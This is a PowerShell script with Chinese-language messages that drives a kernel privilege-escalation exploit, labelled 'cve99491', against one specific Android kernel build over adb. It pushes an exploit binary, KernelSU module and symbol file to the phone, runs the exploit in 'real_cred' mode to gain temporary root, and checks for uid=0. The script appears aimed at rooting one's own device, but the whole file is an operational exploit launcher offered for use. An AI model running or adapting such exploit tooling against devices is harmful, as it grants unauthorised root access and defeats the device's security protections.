param(
    [string]$Serial = "",
    [ValidateSet("kernelsu", "ksunext")]
    [string]$Manager = "kernelsu"
)

$ErrorActionPreference = "Stop"
$HERE = Split-Path -Parent $MyInvocation.MyCommand.Path
$PAYLOAD = Join-Path $HERE "payload"
$WORK = "/data/local/tmp/cve99491"
$REL = "6.12.58-android16-6-g142ddad31e60-abogki576095858-4k"
$SYMS = "ko-syms-$REL.txt"

function Fail([string]$message) {
    Write-Host ""
    Write-Host "错误: $message" -ForegroundColor Red
    exit 1
}

switch ($Manager) {
    "kernelsu" { $PKG = "me.weishu.kernelsu";  $FLAVOR = "kernelsu"; $LABEL = "KernelSU" }
    "ksunext"  { $PKG = "com.rifsxd.ksunext";  $FLAVOR = "next";     $LABEL = "KernelSU Next" }
    default    { Fail "不支持的管理器: $Manager" }
}

$adbCmdInfo = Get-Command adb -ErrorAction SilentlyContinue
if (-not $adbCmdInfo) {
    Fail "找不到 adb。请安装 Android platform-tools，并把 adb 加入 PATH。"
}
$adbCmd = $adbCmdInfo.Source
if (-not $adbCmd) { $adbCmd = "adb" }

$required = @("exp", "ksud", "kernelsu.ko", "profile.json", "extract_manager.sh", $SYMS)
foreach ($f in $required) {
    if (-not (Test-Path (Join-Path $PAYLOAD $f))) {
        Fail "payload 缺少 $f。请完整解压本文件夹。"
    }
}

if (-not $Serial) {
    $allDevices = @()
    & $adbCmd devices | Select-Object -Skip 1 | ForEach-Object {
        if ($_ -match '^(\S+)\s+device\s*$') {
            $allDevices += $Matches[1]
        }
    }
    if ($allDevices.Count -eq 0) {
        Write-Host "未检测到已授权的 USB 调试设备。" -ForegroundColor Yellow
        & $adbCmd devices
        Fail "请开启 USB 调试、连接电脑并在手机上允许调试。"
    }
    $usbDevices = @($allDevices | Where-Object { $_ -notmatch ':' -and $_ -notmatch '_adb-tls-connect' })
    if ($usbDevices.Count -eq 1) {
        $Serial = $usbDevices[0]
    } elseif ($allDevices.Count -eq 1) {
        $Serial = $allDevices[0]
    } else {
        Write-Host "检测到多台设备:" -ForegroundColor Yellow
        $allDevices | ForEach-Object { Write-Host "  $_" }
        Fail "请连接唯一设备，或使用 -Serial 指定序列号，例如: usb_root.bat -Serial <序列号>"
    }
}

function Get-ShellOutput([string]$Command) {
    $out = & $adbCmd -s $Serial shell $Command 2>&1
    return ((($out -join "`n") -replace "`r", "").Trim())
}

function Get-ShellLine([string]$Command) {
    $out = Get-ShellOutput $Command
    if (-not $out) { return "" }
    return (($out -split "`n")[0]).Trim()
}

$state = (& $adbCmd -s $Serial get-state 2>&1 | Out-String).Trim()
if ($state -ne "device") {
    Fail "ADB 设备 $Serial 当前状态为 '$state'。请确认 USB 调试已开启并允许调试。"
}

$model = Get-ShellLine "getprop ro.product.model"
$kernel = Get-ShellLine "uname -r"
Write-Host "ADB 设备: $Serial"
Write-Host "设备型号: $model"
Write-Host "内核版本: $kernel"
if ($kernel -ne $REL) {
    Fail "当前内核不是本脚本支持的 g142 版本: $REL"
}

$mods = Get-ShellLine "grep '^kernelsu ' /proc/modules 2>/dev/null"
if ($mods) {
    Write-Host "检测到 KernelSU 内核模块已加载。"
    Write-Host "如果手机弹出 KernelSU 授权，请允许。"
    $su = Get-ShellOutput "su -c id 2>&1"
    Write-Host $su
    if ($su -match "uid=0") {
        Write-Host "当前已经是临时 root（本次开机有效），不需要重复执行。" -ForegroundColor Green
        exit 0
    }
    Fail "KernelSU 模块已加载但 su 不可用，请重启手机后再试。"
}

$bootId = Get-ShellLine "cat /proc/sys/kernel/random/boot_id 2>/dev/null"
$parked = Get-ShellLine "cat $WORK/PARKED 2>/dev/null"
if ($bootId -and ($bootId -eq $parked)) {
    Fail "当前开机周期存在 PARKED 标记。必须完整重启手机并等待至少 5 分钟后再试。"
}
$ran = Get-ShellLine "cat $WORK/exp.bootid 2>/dev/null"
if ($bootId -and ($bootId -eq $ran)) {
    Fail "本次开机已经运行过一次 99491。请重启手机并等待至少 5 分钟后再试。"
}

$pkgPath = Get-ShellLine "pm path $PKG 2>/dev/null"
if ($pkgPath -notmatch '^package:') {
    Fail "手机上未安装所选管理器 $LABEL ($PKG)。请先安装，或换用 -Manager kernelsu。"
}
Write-Host "管理器: $LABEL ($PKG)"

$upText = Get-ShellLine "cut -d. -f1 /proc/uptime 2>/dev/null"
$up = 0
if ([int]::TryParse($upText, [ref]$up)) {
    Write-Host "已开机: $up 秒"
    if ($up -lt 300) {
        $remain = 300 - $up
        Write-Host "开机不足 5 分钟，等待 $remain 秒后自动继续（Ctrl+C 可取消）..."
        while ($remain -gt 0) {
            Write-Host "`r等待中... $remain 秒" -NoNewline
            Start-Sleep -Seconds 1
            $remain--
        }
        Write-Host ""
    }
} else {
    Write-Host "[!] 未读取到开机时间，继续执行。"
}

Write-Host "部署 payload 到 $WORK ..."
$remove = "mkdir -p $WORK; rm -rf $WORK/cache; rm -f $WORK/exp $WORK/kernelsu.ko $WORK/ksud $WORK/profile.json $WORK/extract_manager.sh $WORK/$SYMS $WORK/ksu-patched.ko $WORK/ksu-patched2.ko"
$removeOut = Get-ShellOutput $remove
if ($removeOut -match "Permission denied") {
    Fail "部署前清理旧文件失败: $removeOut"
}

foreach ($f in $required) {
    Write-Host "  push $f"
    $local = Join-Path $PAYLOAD $f
    & $adbCmd -s $Serial push $local "$WORK/$f" | Out-Null
    if ($LASTEXITCODE -ne 0) {
        Fail "adb push 失败: $f"
    }
}
Get-ShellOutput "chmod 755 $WORK/exp $WORK/ksud" | Out-Null

if ($Manager -eq "kernelsu") {
    $ksud = "$WORK/ksud"
    $ko = "$WORK/kernelsu.ko"
    Write-Host "使用内置 KernelSU 官方 ksud/LKM。"
} else {
    Write-Host "从管理器安装包中提取 ksud/LKM..."
    $ex = Get-ShellOutput "sh $WORK/extract_manager.sh $PKG $WORK 2>&1"
    Write-Host $ex
    if ($ex -notmatch "MGR_OK") {
        Fail "管理器载荷提取失败。请确认管理器已安装，或改用 -Manager kernelsu。"
    }
    $ksud = "$WORK/cache/ksud"
    $ko = "$WORK/cache/kernelsu.ko"
}

Write-Host "开始执行 99491 提权，通常需要 1-3 分钟。"
Write-Host "请保持手机亮屏，不要触摸屏幕、不要切换应用。"
$cmd = "cd $WORK && CVE99491_KSUD=$ksud CVE99491_KO=$ko CVE99491_KSU_MANAGER=$PKG CVE99491_FLAVOR=$FLAVOR ./exp --mode=real_cred --ksu --profile ./profile.json --workdir $WORK --pm-backend=pm --syms ./$SYMS 2>&1"
& $adbCmd -s $Serial shell $cmd 2>&1 | ForEach-Object { Write-Host $_ }

Write-Host ""
Write-Host "检查 root 是否生效..."
Write-Host "如果手机弹出 KernelSU 授权，请允许。"
$su = Get-ShellOutput "su -c id 2>&1"
Write-Host $su
if ($su -match "uid=0") {
    Write-Host "临时 ROOT 成功（仅本次开机有效，重启后失效）。" -ForegroundColor Green
    Write-Host "请打开 KernelSU 管理器，确认状态显示“工作中”。"
    exit 0
}

Write-Host "临时 ROOT 失败。请重启手机并等待至少 5 分钟后再试；不要在同一开机周期重复运行。" -ForegroundColor Red
exit 1
